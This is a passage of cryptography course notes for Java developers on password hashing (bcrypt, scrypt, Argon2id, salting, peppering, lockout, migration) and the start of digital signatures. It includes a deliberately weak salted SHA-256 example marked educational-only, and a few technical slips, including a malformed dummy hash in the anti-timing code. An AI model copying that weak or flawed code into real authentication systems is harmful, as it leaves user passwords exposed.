   → ECB mode leaks patterns. Always use GCM or CBC with HMAC.

3. "I'll store the encryption key in application.properties"
   → Use a secrets manager (Vault, AWS Secrets Manager)

4. "1024-bit RSA should be enough"
   → It was broken years ago. Use 2048+ minimum.

5. "new Random() is fine for generating tokens"
   → Predictable! Always use ``SecureRandom`` for security.

6. "I'll use the same IV every time for simplicity"
   → Same IV + same key = pattern leakage. IV must be unique per encryption.

--- 
##  SESSION 2 COMPLETE

**Key Takeaways:**
- Encoding ≠ Encryption ≠ Hashing - know when to use each
- AES-GCM is your go-to symmetric encryption
- Never use ECB mode - patterns leak through
- RSA/ECC for key exchange and signatures, not bulk data
- Key size matters: AES-256, RSA-2048+ minimum
- Always use ``SecureRandom`` for cryptographic operations

#  CRYPTOGRAPHY FOR DEVELOPERS (Part 2) Password Hashing - The Art of Storing Secrets You Can't Read

## 1. WHY HASH PASSWORDS? (Not Encrypt!)

**The Core Question:** Why can't we just encrypt passwords?

```
ENCRYPTION PROBLEM:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Password: "MySecret123"                                                │
│       │                                                                 │
│       ▼                                                                 │
│  Encrypted: "x7Kj9mNpQ2..."  +  Key: "masterkey123"                     │
│       │                              │                                  │
│       │                              │                                  │
│       ▼                              ▼                                  │
│  Stored in Database            Stored... WHERE?                         │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

**PROBLEM 1: If attacker gets the key, ALL passwords exposed instantly**   
==**PROBLEM 2: You don't NEED to read passwords - just verify them**==         
**PROBLEM 3: Insider threat - anyone with key access sees all passwords**

```
HASHING SOLUTION:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Password: "MySecret123"                                                │
│       │                                                                 │
│       ▼                                                                 │
│  Hash: "$2a$12$LQv3c1yqBwe..."  (ONE-WAY, cannot reverse!)              │
│       │                                                                 │
│       ▼                                                                 │
│  Stored in Database                                                     │
│                                                                         │
│  TO VERIFY:                                                             │
│  1. User enters password                                                │
│  2. Hash the input                                                      │
│  3. Compare hashes                                                      │
│  4. If match → password correct                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

Even if database is stolen, ==attacker has **HASHES**, not **PASSWORDS**== They must crack each hash individually (if done right, takes years)

---

## 2. HASHING ALGORITHMS - The Evolution

### The Broken Ones: MD5 and SHA-1

```
┌─────────────────────────────────────────────────────────────────────────┐
│                     ❌ MD5 - COMPLETELY BROKEN                          │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Created: 1991                                                          │
│  Output: 128-bit (32 hex characters)                                    │
│  Status: BROKEN since 2004                                              │
│                                                                         │
│  Example:                                                               │
│  "password" → "5f4dcc3b5aa765d61d8327deb882cf99"                        │
│                                                                         │
│  WHY IT'S BROKEN:                                                       │
│  • Collision attacks: Two different inputs can produce same hash        │
│  • Speed: Modern GPU can compute 50+ BILLION MD5 hashes per second      │
│  • Rainbow tables: Pre-computed tables exist for all common passwords   │
│                                                                         │
│  NEVER USE MD5 FOR:                                                     │
│  • Passwords                                                            │
│  • Security tokens                                                      │
│  • Digital signatures                                                   │
│  • Anything security-related!                                           │
│                                                                         │
│  MD5 is ONLY acceptable for:                                            │
│  • Non-security checksums (file integrity where attacks aren't a concern)│
│  • Legacy system compatibility (with migration plan)                    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────────────────┐
│                     ❌ SHA-1 - BROKEN                                   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Created: 1995                                                          │
│  Output: 160-bit (40 hex characters)                                    │
│  Status: BROKEN since 2017 (SHAttered attack)                           │
│                                                                         │
│  Example:                                                               │
│  "password" → "5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8"                │
│                                                                         │
│  WHY IT'S BROKEN:                                                       │
│  • Google demonstrated practical collision in 2017                      │
│  • Still too fast for password hashing (10+ billion/sec on GPU)         │
│  • Deprecated by browsers, certificate authorities                      │
│                                                                         │
│  NEVER USE SHA-1 FOR NEW SYSTEMS                                        │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### The "Okay for Data" Ones: SHA-256, SHA-512

```
┌─────────────────────────────────────────────────────────────────────────┐
│                     ⚠️ SHA-256/512 - GOOD FOR DATA, BAD FOR PASSWORDS   │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  SHA-256 Output: 256-bit (64 hex characters)                            │
│  SHA-512 Output: 512-bit (128 hex characters)                           │
│  Status: SECURE for integrity, NOT for passwords                        │
│                                                                         │
│  Example:                                                               │
│  "password" → "5e884898da28047d9166169...f7306bbf" (SHA-256)            │
│                                                                         │
│  WHY NOT FOR PASSWORDS:                                                 │
│  • Designed to be FAST (that's bad for passwords!)                      │
│  • GPU can compute 5+ billion SHA-256 hashes per second                 │
│  • No built-in salt                                                     │
│  • No work factor / cost parameter                                      │
│                                                                         │
│  GOOD FOR:                                                              │
│  ✅ File integrity verification                                         │
│  ✅ Digital signatures                                                  │
│  ✅ HMAC (keyed hashing)                                                │
│  ✅ Blockchain                                                          │
│  ✅ JWTs signature verification                                         │
│                                                                         │
│  BAD FOR:                                                               │
│  ❌ Password storage (too fast!)                                        │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### The Password Hashing Champions: ``bcrypt``, ``scrypt``, ``Argon2``


THE KEY INSIGHT:
- Regular hash functions are designed to be FAST.
- ==**Password hash functions are designed to be SLOW.==**

Why slow is good:
- User logs in once → 100ms delay is unnoticeable
- Attacker tries 1 billion passwords → 100ms × 1 billion = 3,170 YEARS


---

## 3. ``BCRYPT`` - The Industry Standard

```
┌─────────────────────────────────────────────────────────────────────────┐
│                     ✅ BCRYPT - RECOMMENDED                             │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Created: 1999 (based on Blowfish cipher)                               │
│  Output: 60 characters                                                  │
│  Status: SECURE and widely supported                                    │
│                                                                         │
│  KEY FEATURES:                                                          │
│  • Built-in salt (automatic, unique per password)                       │
│  • Configurable work factor (cost)                                      │
│  • Deliberately slow                                                    │
│  • GPU-resistant (memory-hard operations)                               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Anatomy of a ``bcrypt`` Hash

```
$2a$12$LQv3c1yqBWVHxkd0LHAkCOYz6TtxMQJqhN8/X4.qHXeVZ5cLKoWWC
│ │  │  │                      │
│ │  │  │                      └── Hash (31 chars)
│ │  │  │
│ │  │  └── Salt (22 chars, Base64)
│ │  │
│ │  └── Cost factor (12 = 2^12 = 4096 iterations)
│ │
│ └── Algorithm version (2a, 2b, 2y)
│
└── bcrypt identifier
```

### Cost Factor Explained

**==How many times the algorithm iterates==**

```
Cost    Iterations    Time (approximate)
────────────────────────────────────────
  4         16           ~1 ms
  8        256          ~10 ms
 10       1024          ~50 ms
 12       4096         ~200 ms    ← RECOMMENDED MINIMUM
 14      16384         ~800 ms
 16      65536        ~3 seconds

Rule: Choose cost so hashing takes 100-500ms on YOUR server
      Increase cost as hardware gets faster
```

### ``bcrypt`` in Java (Spring Security)

```java
import org.springframework.security.crypto.bcrypt.BCryptPasswordEncoder;
import org.springframework.security.crypto.password.PasswordEncoder;

@Configuration
public class SecurityConfig {
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        // Cost factor of 12 (default is 10)
        return new BCryptPasswordEncoder(12);
    }
}

@Service
public class UserService {
    
    private final PasswordEncoder passwordEncoder;
    private final UserRepository userRepository;
    
    public UserService(PasswordEncoder passwordEncoder, UserRepository userRepository) {
        this.passwordEncoder = passwordEncoder;
        this.userRepository = userRepository;
    }
    
    /**
     * Register new user - hash password before storing
     */
    public User registerUser(String username, String rawPassword) {
        // Hash the password (salt is generated automatically!)
        String hashedPassword = passwordEncoder.encode(rawPassword);
        
        User user = new User();
        user.setUsername(username);
        user.setPassword(hashedPassword);  // Store the hash, NEVER the raw password
        
        return userRepository.save(user);
    }
    
    /**
     * Authenticate user - compare input with stored hash
     */
    public boolean authenticate(String username, String rawPassword) {
        User user = userRepository.findByUsername(username)
            .orElseThrow(() -> new UsernameNotFoundException("User not found"));
        
        // matches() extracts salt from stored hash and compares
        return passwordEncoder.matches(rawPassword, user.getPassword());
    }
}
```

### How ``bcrypt`` Verification Works
```
STORED HASH: $2a$12$LQv3c1yqBWVHxkd0LHAkCOYz6TtxMQJqhN8/X4.qHXeVZ5cLKoWWC

User enters: "password123"

Step 1: Extract salt from stored hash
        Salt = "LQv3c1yqBWVHxkd0LHAkCO"

Step 2: Hash input with SAME salt and cost
        bcrypt("password123", salt, cost=12)
        
Step 3: Compare result with stored hash
        If match → password correct
        If not → password wrong

The salt is NOT secret - it's stored with the hash.
Its purpose is to make each hash unique.
```

---

## 4. ``SCRYPT`` - Memory-Hard Hashing
```
┌─────────────────────────────────────────────────────────────────────────┐
│                     ✅ SCRYPT - MEMORY-HARD                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Created: 2009                                                          │
│  Designed by: Colin Percival (Tarsnap)                                  │
│  Status: SECURE, used by cryptocurrencies (Litecoin, Dogecoin)          │
│                                                                         │
│  KEY FEATURES:                                                          │
│  • Memory-hard: Requires lots of RAM to compute                         │
│  • Makes GPU/ASIC attacks expensive (need memory, not just compute)     │
│  • Configurable CPU cost, memory cost, parallelization                  │
│                                                                         │
│  PARAMETERS:                                                            │
│  • N (CPU/memory cost): Power of 2 (e.g., 16384)                        │
│  • r (block size): Usually 8                                            │
│  • p (parallelization): Usually 1                                       │
│                                                                         │
│  WHEN TO USE:                                                           │
│  • When you want GPU resistance                                         │
│  • When memory availability is controllable                             │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### ``scrypt`` in Java

```java
import org.springframework.security.crypto.scrypt.SCryptPasswordEncoder;

@Configuration
public class SecurityConfig {
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        // Parameters: cpuCost, memoryCost, parallelization, keyLength, saltLength
        // Defaults: 16384, 8, 1, 32, 64
        return new SCryptPasswordEncoder(
            16384,  // N - CPU cost (power of 2)
            8,      // r - memory cost
            1,      // p - parallelization
            32,     // key length
            16      // salt length
        );
    }
}
```

---

## 5. ``ARGON2`` - The Modern Champion
```
┌─────────────────────────────────────────────────────────────────────────┐
│                     ✅ ARGON2ID - RECOMMENDED FOR NEW PROJECTS           │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Created: 2015                                                          │
│  Status: Winner of Password Hashing Competition (PHC)                   │
│  Variants:                                                              │
│    • Argon2d: GPU-resistant (side-channel vulnerable)                   │
│    • Argon2i: Side-channel resistant (less GPU-resistant)               │
│    • Argon2id: HYBRID - Best of both! ← USE THIS ONE                    │
│                                                                         │
│  KEY FEATURES:                                                          │
│  • Memory-hard (configurable memory usage)                              │
│  • Time-hard (configurable iterations)                                  │
│  • Parallelism support                                                  │
│  • Resistant to GPU, FPGA, and ASIC attacks                             │
│  • Modern design, learned from bcrypt/scrypt weaknesses                 │
│                                                                         │
│  PARAMETERS:                                                            │
│  • Memory: Amount of RAM (in KB)                                        │
│  • Iterations: Time cost                                                │
│  • Parallelism: Number of threads                                       │
│                                                                         │
│  RECOMMENDED SETTINGS (OWASP):                                          │
│  • Memory: 64 MB (65536 KB)                                             │
│  • Iterations: 3                                                        │
│  • Parallelism: 4                                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

### ``Argon2`` in Java (Spring Security 5.3+)

```java
import org.springframework.security.crypto.argon2.Argon2PasswordEncoder;

@Configuration
public class SecurityConfig {
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        // Parameters: saltLength, hashLength, parallelism, memory (KB), iterations
        return new Argon2PasswordEncoder(
            16,     // salt length (bytes)
            32,     // hash length (bytes)
            4,      // parallelism (threads)
            65536,  // memory in KB (64 MB)
            3       // iterations
        );
    }
}

// Using default (reasonable) settings:
@Bean
public PasswordEncoder simpleArgon2Encoder() {
    return Argon2PasswordEncoder.defaultsForSpringSecurity_v5_8();
}
```

### Argon2 Hash Anatomy
```
$argon2id$v=19$m=65536,t=3,p=4$c2FsdHNhbHRzYWx0$hash...
│        │    │              │                  │
│        │    │              │                  └── Hash (Base64)
│        │    │              │
│        │    │              └── Salt (Base64)
│        │    │
│        │    └── Parameters: m=memory, t=iterations, p=parallelism
│        │
│        └── Version
│
└── Algorithm (argon2id)
```

---

## 6. COMPARISON: Which One to Choose?
```
┌───────────────┬─────────────┬─────────────┬─────────────┬──────────────┐
│               │   bcrypt    │   scrypt    │  Argon2id   │   SHA-256    │
├───────────────┼─────────────┼─────────────┼─────────────┼──────────────┤
│ Year          │    1999     │    2009     │    2015     │    2001      │
├───────────────┼─────────────┼─────────────┼─────────────┼──────────────┤
│ Memory-Hard   │   Partial   │     Yes     │     Yes     │     No       │
├───────────────┼─────────────┼─────────────┼─────────────┼──────────────┤
│ GPU Resistant │   Partial   │     Yes     │     Yes     │     No       │
├───────────────┼─────────────┼─────────────┼─────────────┼──────────────┤
│ Built-in Salt │     Yes     │     Yes     │     Yes     │     No       │
├───────────────┼─────────────┼─────────────┼─────────────┼──────────────┤
│ Adjustable    │     Yes     │     Yes     │     Yes     │     No       │
│ Work Factor   │             │             │             │              │
├───────────────┼─────────────┼─────────────┼─────────────┼──────────────┤
│ Library       │  Excellent  │    Good     │    Good     │  Excellent   │
│ Support       │             │             │             │              │
├───────────────┼─────────────┼─────────────┼─────────────┼──────────────┤
│ Recommended   │     ✅      │     ✅      │    ✅✅     │     ❌      │
│ for Passwords │             │             │   (best)    │              │
└───────────────┴─────────────┴─────────────┴─────────────┴──────────────┘

```

DECISION GUIDE:
━━━━━━━━━━━━━━━
- ==**New project, modern stack → ``Argon2id``**==
- ==**Need maximum compatibility → ``bcrypt``**==
- ==**Already using ``bcrypt`` → Keep it (it's still secure)==**
- Legacy system with SHA-256 → Migrate to ``bcrypt``/``Argon2id``!

---

## 7. SALTING - Why It's Essential

### The Rainbow Table Attack
```
WITHOUT SALT:

Password      SHA-256 Hash
─────────────────────────────────────────────────────────────────
"password"    5e884898da28047d9166169...
"123456"      8d969eef6ecad3c29a3a629...
"qwerty"      65e84be33532fb784c48129...
```

**==Attacker pre-computes hashes for millions of common passwords. If your hash matches one in their table → instant crack!==**

This is a RAINBOW TABLE attack.

```
WITH SALT:

User 1: password = "password", salt = "x7Kj9m"
        Hash = bcrypt("password" + "x7Kj9m") = "$2a$12$x7Kj9m..."

User 2: password = "password", salt = "Np2Qw8"
        Hash = bcrypt("password" + "Np2Qw8") = "$2a$12$Np2Qw8..."

SAME PASSWORD, DIFFERENT HASHES!

Attacker's rainbow table is now USELESS.
They must crack each user's password individually.
```

### Salt Rules

✅ CORRECT SALT USAGE:
- Unique salt for EVERY password (even if passwords are same)
- Cryptographically random (use SecureRandom)
- At least 16 bytes (128 bits)
- Store salt alongside hash (it's NOT secret)
- Generate NEW salt on password change

❌ WRONG SALT USAGE:
- Same salt for all users (defeats the purpose!)
- Predictable salt (username, email, timestamp)
- Short salt (< 16 bytes)
- Treating salt as secret


### Manual Salting with SHA-256 (Educational Only!)


```java
// ⚠️ EDUCATIONAL EXAMPLE - Use bcrypt/Argon2 in production!
// This shows HOW salting works, not how you should implement passwords

public class ManualSaltExample {
    
    public static String hashWithSalt(String password) {
        // Generate random salt
        byte[] salt = new byte[16];
        new SecureRandom().nextBytes(salt);
        
        // Combine password + salt
        String combined = password + Base64.getEncoder().encodeToString(salt);
        
        // Hash the combination
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        byte[] hash = md.digest(combined.getBytes(StandardCharsets.UTF_8));
        
        // Store: salt + hash (both needed for verification)
        return Base64.getEncoder().encodeToString(salt) + ":" + 
               Base64.getEncoder().encodeToString(hash);
    }
    
    public static boolean verify(String password, String stored) {
        String[] parts = stored.split(":");
        String salt = parts[0];
        String storedHash = parts[1];
        
        // Recreate hash with same salt
        String combined = password + salt;
        MessageDigest md = MessageDigest.getInstance("SHA-256");
        byte[] hash = md.digest(combined.getBytes(StandardCharsets.UTF_8));
        String computedHash = Base64.getEncoder().encodeToString(hash);
        
        // Compare (use constant-time comparison in production!)
        return storedHash.equals(computedHash);
    }
}

// ✅ IN PRODUCTION, JUST USE:
passwordEncoder.encode(password);      // Salt handled automatically
passwordEncoder.matches(input, hash);  // Verification handled automatically
```

---

## 8. PEPPERING - Defense in Depth

**==SALT: Unique per password, stored with hash, NOT secret**== 
==**PEPPER: Same for all passwords, stored SEPARATELY, IS secret==**
```
┌─────────────────────────────────────────────────────────────────────────┐
│                           PEPPERING                                     │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Hash = bcrypt(password + pepper, salt)                                 │
│                                                                         │
│  PEPPER stored in:                                                      │
│  • Environment variable                                                 │
│  • Secrets manager (Vault, AWS Secrets Manager)                         │
│  • Hardware Security Module (HSM)                                       │
│  • NEVER in the database!                                               │
│                                                                         │
│  WHY PEPPER:                                                            │
│  • If database is stolen, attacker has hashes but NOT pepper            │
│  • Adds another layer even if bcrypt is somehow weakened                │
│  • Defense in depth                                                     │
│                                                                         │
│  TRADEOFFS:                                                             │
│  • Pepper rotation is complex                                           │
│  • If pepper is lost, ALL passwords become unverifiable                 │
│  • Adds operational complexity                                          │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Implementing Pepper in Spring

```java
@Service
public class PepperedPasswordService {
    
    private final PasswordEncoder encoder = new BCryptPasswordEncoder(12);
    
    @Value("${security.password.pepper}")  // From environment/secrets
    private String pepper;
    
    public String hashPassword(String rawPassword) {
        // Add pepper before hashing
        String peppered = rawPassword + pepper;
        return encoder.encode(peppered);
    }
    
    public boolean verifyPassword(String rawPassword, String storedHash) {
        // Add same pepper before verification
        String peppered = rawPassword + pepper;
        return encoder.matches(peppered, storedHash);
    }
}
```

### Alternative: HMAC-based Pepper

```java
@Service
public class HmacPepperService {
    
    @Value("${security.password.pepper}")
    private String pepperKey;
    
    private final PasswordEncoder bcrypt = new BCryptPasswordEncoder(12);
    
    /**
     * More secure: Use HMAC instead of concatenation
     */
    public String hashPassword(String rawPassword) throws Exception {
        // HMAC the password with pepper
        Mac mac = Mac.getInstance("HmacSHA256");
        SecretKeySpec keySpec = new SecretKeySpec(
            pepperKey.getBytes(StandardCharsets.UTF_8), "HmacSHA256"
        );
        mac.init(keySpec);
        byte[] hmacResult = mac.doFinal(rawPassword.getBytes(StandardCharsets.UTF_8));
        String pepperedPassword = Base64.getEncoder().encodeToString(hmacResult);
        
        // Then bcrypt the HMAC result
        return bcrypt.encode(pepperedPassword);
    }
    
    public boolean verifyPassword(String rawPassword, String storedHash) throws Exception {
        // Same HMAC process
        Mac mac = Mac.getInstance("HmacSHA256");
        SecretKeySpec keySpec = new SecretKeySpec(
            pepperKey.getBytes(StandardCharsets.UTF_8), "HmacSHA256"
        );
        mac.init(keySpec);
        byte[] hmacResult = mac.doFinal(rawPassword.getBytes(StandardCharsets.UTF_8));
        String pepperedPassword = Base64.getEncoder().encodeToString(hmacResult);
        
        return bcrypt.matches(pepperedPassword, storedHash);
    }
}
```

---

## 9. COMPLETE SECURE PASSWORD IMPLEMENTATION

```java
import org.springframework.security.crypto.argon2.Argon2PasswordEncoder;
import org.springframework.security.crypto.password.PasswordEncoder;

@Configuration
public class PasswordConfig {
    
    @Bean
    public PasswordEncoder passwordEncoder() {
        // Argon2id with strong parameters
        return new Argon2PasswordEncoder(
            16,      // salt length
            32,      // hash length  
            4,       // parallelism
            65536,   // 64 MB memory
            3        // iterations
        );
    }
}

@Entity
@Table(name = "users")
public class User {
    
    @Id
    @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;
    
    @Column(unique = true, nullable = false)
    private String username;
    
    @Column(nullable = false)
    private String passwordHash;  // NEVER name it just "password"
    
    @Column(nullable = false)
    private Instant passwordChangedAt;
    
    @Column(nullable = false)
    private int failedLoginAttempts;
    
    @Column
    private Instant lockedUntil;
    
    // Getters, setters...
}

@Service
@Transactional
public class AuthenticationService {
    
    private static final int MAX_FAILED_ATTEMPTS = 5;
    private static final Duration LOCKOUT_DURATION = Duration.ofMinutes(15);
    
    private final PasswordEncoder passwordEncoder;
    private final UserRepository userRepository;
    
    public AuthenticationService(PasswordEncoder passwordEncoder, 
                                  UserRepository userRepository) {
        this.passwordEncoder = passwordEncoder;
        this.userRepository = userRepository;
    }
    
    /**
     * Register new user with secure password storage
     */
    public User register(String username, String rawPassword) {
        // Validate password strength (covered in later session)
        validatePasswordStrength(rawPassword);
        
        User user = new User();
        user.setUsername(username.toLowerCase().trim());
        user.setPasswordHash(passwordEncoder.encode(rawPassword));
        user.setPasswordChangedAt(Instant.now());
        user.setFailedLoginAttempts(0);
        
        return userRepository.save(user);
    }
    
    /**
     * Authenticate user with brute-force protection
     */
    public AuthResult authenticate(String username, String rawPassword) {
        // Constant-time lookup to prevent timing attacks
        Optional<User> userOpt = userRepository.findByUsername(
            username.toLowerCase().trim()
        );
        
        // Always perform password check to prevent user enumeration
        // (timing attack: if user doesn't exist, response is faster)
        if (userOpt.isEmpty()) {
            // Hash a dummy password to maintain constant time
            passwordEncoder.matches(rawPassword, 
                "$argon2id$v=19$m=65536,t=3,p=4$dummy$dummyhash");
            return AuthResult.failure("Invalid credentials");
        }
        
        User user = userOpt.get();
        
        // Check if account is locked
        if (user.getLockedUntil() != null && 
            Instant.now().isBefore(user.getLockedUntil())) {
            return AuthResult.failure("Account locked. Try again later.");
        }
        
        // Verify password
        boolean matches = passwordEncoder.matches(rawPassword, user.getPasswordHash());
        
        if (matches) {
            // Reset failed attempts on success
            user.setFailedLoginAttempts(0);
            user.setLockedUntil(null);
            userRepository.save(user);
            return AuthResult.success(user);
        } else {
            // Increment failed attempts
            int attempts = user.getFailedLoginAttempts() + 1;
            user.setFailedLoginAttempts(attempts);
            
            if (attempts >= MAX_FAILED_ATTEMPTS) {
                user.setLockedUntil(Instant.now().plus(LOCKOUT_DURATION));
            }
            
            userRepository.save(user);
            return AuthResult.failure("Invalid credentials");
        }
    }
    
    /**
     * Change password - requires current password verification
     */
    public void changePassword(Long userId, String currentPassword, 
                               String newPassword) {
        User user = userRepository.findById(userId)
            .orElseThrow(() -> new UserNotFoundException(userId));
        
        // Verify current password
        if (!passwordEncoder.matches(currentPassword, user.getPasswordHash())) {
            throw new InvalidCredentialsException("Current password is incorrect");
        }
        
        // Prevent password reuse (compare with current)
        if (passwordEncoder.matches(newPassword, user.getPasswordHash())) {
            throw new PasswordPolicyException("New password cannot be same as current");
        }
        
        // Validate and set new password
        validatePasswordStrength(newPassword);
        user.setPasswordHash(passwordEncoder.encode(newPassword));
        user.setPasswordChangedAt(Instant.now());
        
        userRepository.save(user);
        
        // Invalidate all sessions (covered in Sessions topic)
        sessionService.invalidateAllSessions(userId);
    }
    
    private void validatePasswordStrength(String password) {
        // Minimum requirements (will cover in detail later)
        if (password.length() < 12) {
            throw new PasswordPolicyException("Password must be at least 12 characters");
        }
        // Add more rules: complexity, common password check, etc.
    }
}
```

---

## 10. MIGRATING FROM WEAK HASHES

If you have legacy ``MD5/SHA-1`` passwords:

```java
@Service
public class PasswordMigrationService {
    
    private final PasswordEncoder modernEncoder;  // Argon2
    private final UserRepository userRepository;
    
    /**
     * Strategy: Migrate on next successful login
     */
    public AuthResult authenticateAndMigrate(String username, String password) {
        User user = userRepository.findByUsername(username).orElse(null);
        if (user == null) return AuthResult.failure("Invalid credentials");
        
        String storedHash = user.getPasswordHash();
        
        // Check hash format to determine algorithm
        if (storedHash.startsWith("$argon2") || storedHash.startsWith("$2")) {
            // Already modern - use normal verification
            if (modernEncoder.matches(password, storedHash)) {
                return AuthResult.success(user);
            }
        } else if (isLegacyMd5Hash(storedHash)) {
            // Legacy MD5 - verify with MD5, then upgrade
            if (verifyMd5(password, storedHash)) {
                // Migrate to modern hash
                String newHash = modernEncoder.encode(password);
                user.setPasswordHash(newHash);
                userRepository.save(user);
                
                log.info("Migrated password hash for user: {}", username);
                return AuthResult.success(user);
            }
        }
        
        return AuthResult.failure("Invalid credentials");
    }
    
    private boolean isLegacyMd5Hash(String hash) {
        // MD5 produces 32 hex characters
        return hash.length() == 32 && hash.matches("[a-fA-F0-9]+");
    }
    
    private boolean verifyMd5(String password, String md5Hash) {
        String computed = DigestUtils.md5Hex(password);
        return computed.equalsIgnoreCase(md5Hash);
    }
}
```

---

## ✅ SECURITY CHECKLIST 
```
□ NEVER store passwords in plaintext
□ NEVER use MD5 or SHA-1 for passwords
□ NEVER use fast hashes (SHA-256) for passwords
□ USE bcrypt (cost 12+) or Argon2id for all passwords
□ Salt is automatic with bcrypt/Argon2 - don't manually implement
□ Consider peppering for defense in depth (store pepper in secrets manager)
□ Implement brute-force protection (account lockout)
□ Prevent user enumeration (constant-time responses)
□ Log authentication failures (but NOT passwords!)
□ Invalidate sessions on password change
□ Have a migration plan for legacy hashes
```

---

## 🚫 COMMON MISTAKES
```
1. "MD5 is fine, we add a salt"
   → MD5 is fundamentally broken. Salt doesn't fix collision vulnerabilities.

2. "We use SHA-256, that's secure"
   → SHA-256 is too fast for passwords. GPU cracks billions per second.

3. "Our salt is the username"
   → Predictable salt defeats the purpose. Use cryptographically random salt.

4. "Same salt for all users is fine"
   → This allows pre-computation attacks across your entire user base.

5. "bcrypt cost of 4 is enough, it's still slow"
   → Cost 4 = ~1ms. Attacker can try millions per second. Use 12+.

6. "We store the pepper in the database too"
   → Defeats the purpose! Pepper must be separate from database.

7. "If password is wrong, respond 'user not found'"
   → This leaks which usernames exist. Always say "invalid credentials."
```

---
##  SESSION 3 

**Key Takeaways:**
- Passwords must be HASHED (one-way), never encrypted (reversible)
- MD5 and SHA-1 are BROKEN - never use for security
- ``bcrypt``, ``scrypt``, ``Argon2id`` are designed for passwords (intentionally slow)
- Salt makes each hash unique, defeating rainbow tables
- Pepper adds defense in depth (separate secret)
- Modern algorithms handle salt automatically - don't reinvent the wheel
- Migrate legacy hashes progressively on user login

# CRYPTOGRAPHY FOR DEVELOPERS (Part 3) Digital Signatures, Certificates & TLS - The Trust Infrastructure



## 1. DIGITAL SIGNATURES - Proving "I Wrote This"

### The Problem Signatures Solve

```
SCENARIO: Alice sends Bob a message "Transfer $1000 to Bob"

WITHOUT SIGNATURES:

Alice ─────── "Transfer $1000 to Bob" ──────► Bob
                        │
                        │ Attacker intercepts
                        ▼
              "Transfer $10000 to Attacker"
                        │
                        └──────────────────────► Bob (thinks it's from Alice!)
```

PROBLEMS:
1. **Bob can't verify the message is really FROM Alice (authenticity)**
2. **Bob can't verify the message wasn't MODIFIED (integrity)**
3. **Alice can later deny sending it (non-repudiation)**

### How Digital Signatures Work

```
SIGNING (Alice):
┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Original Message: "Transfer $1000 to Bob"                              │
│         │                                                               │
│         ▼                                                               │
│  ┌─────────────┐                                                        │
│  │   HASH      │  (SHA-256)                                             │
│  └─────────────┘                                                        │
│         │                                                               │
│         ▼                                                               │
│  Hash: "a1b2c3d4..."                                                    │
│         │                                                               │
│         │  + Alice's PRIVATE Key 🔐                                     │
│         ▼                                                               │
│  ┌─────────────┐                                                        │
│  │   ENCRYPT   │  (RSA/ECDSA)                                           │
│  └─────────────┘                                                        │
│         │                                                               │
│         ▼                                                               │
│  Signature: "x7Kj9mNp..."                                               │
│                                                                         │
│  Alice sends: Message + Signature                                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘


VERIFICATION (Bob):
┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Received: Message + Signature                                          │
│                                                                         │
│  STEP 1: Hash the received message                                      │
│  ┌─────────────┐                                                        │
│  │   HASH      │  "Transfer $1000 to Bob" → "a1b2c3d4..."               │
│  └─────────────┘                                                        │
│                                                                         │
│  STEP 2: Decrypt signature with Alice's PUBLIC key 🔓                   │
│  ┌─────────────┐                                                        │
│  │   DECRYPT   │  "x7Kj9mNp..." → "a1b2c3d4..."                         │
│  └─────────────┘                                                        │
│                                                                         │
│  STEP 3: Compare                                                        │
│                                                                         │
│  Hash from message: "a1b2c3d4..."                                       │
│  Hash from signature: "a1b2c3d4..."                                     │
│                       ════════════                                      │
│                         MATCH! ✅                                        │
│                                                                         │
│  ✓ Message is authentic (only Alice has the private key)                │
│  ✓ Message has integrity (hash matches)                                 │
│  ✓ Alice cannot deny sending it (non-repudiation)                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Signature Algorithms

```
┌─────────────────┬────────────────────────────────────────────────────────┐
│ Algorithm       │ Description                                            │
├─────────────────┼────────────────────────────────────────────────────────┤
│ RSA-SHA256      │ RSA signature with SHA-256 hash                        │
│                 │ • Widely supported                                     │
│                 │ • Larger signatures (256-512 bytes)                    │
│                 │ • Use RSA-2048 or RSA-4096 keys                        │
├─────────────────┼────────────────────────────────────────────────────────┤
│ ECDSA           │ Elliptic Curve Digital Signature Algorithm             │
│                 │ • Smaller signatures (64-72 bytes)                     │
│                 │ • Faster than RSA                                      │
│                 │ • Use P-256 or P-384 curves                            │
├─────────────────┼────────────────────────────────────────────────────────┤
│ Ed25519         │ Edwards-curve Digital Signature Algorithm              │
│                 │ • Modern, fast, secure                                 │
│                 │ • Fixed 64-byte signatures                             │
│                 │ • Recommended for new systems                          │
├─────────────────┼────────────────────────────────────────────────────────┤
│ RSA-SHA1        │ ❌ DEPRECATED - SHA-1 is broken                        │
│ DSA             │ ❌ DEPRECATED - Use ECDSA instead                      │
└─────────────────┴────────────────────────────────────────────────────────┘
```

### Digital Signatures in Java

java

```java
import java.security.*;
import java.util.Base64;

public class DigitalSignatureExample {
    
    private static final String ALGORITHM = "SHA256withRSA";
    
    /**
     * Generate RSA key pair for signing
     */
    public static KeyPair generateKeyPair() throws Exception {
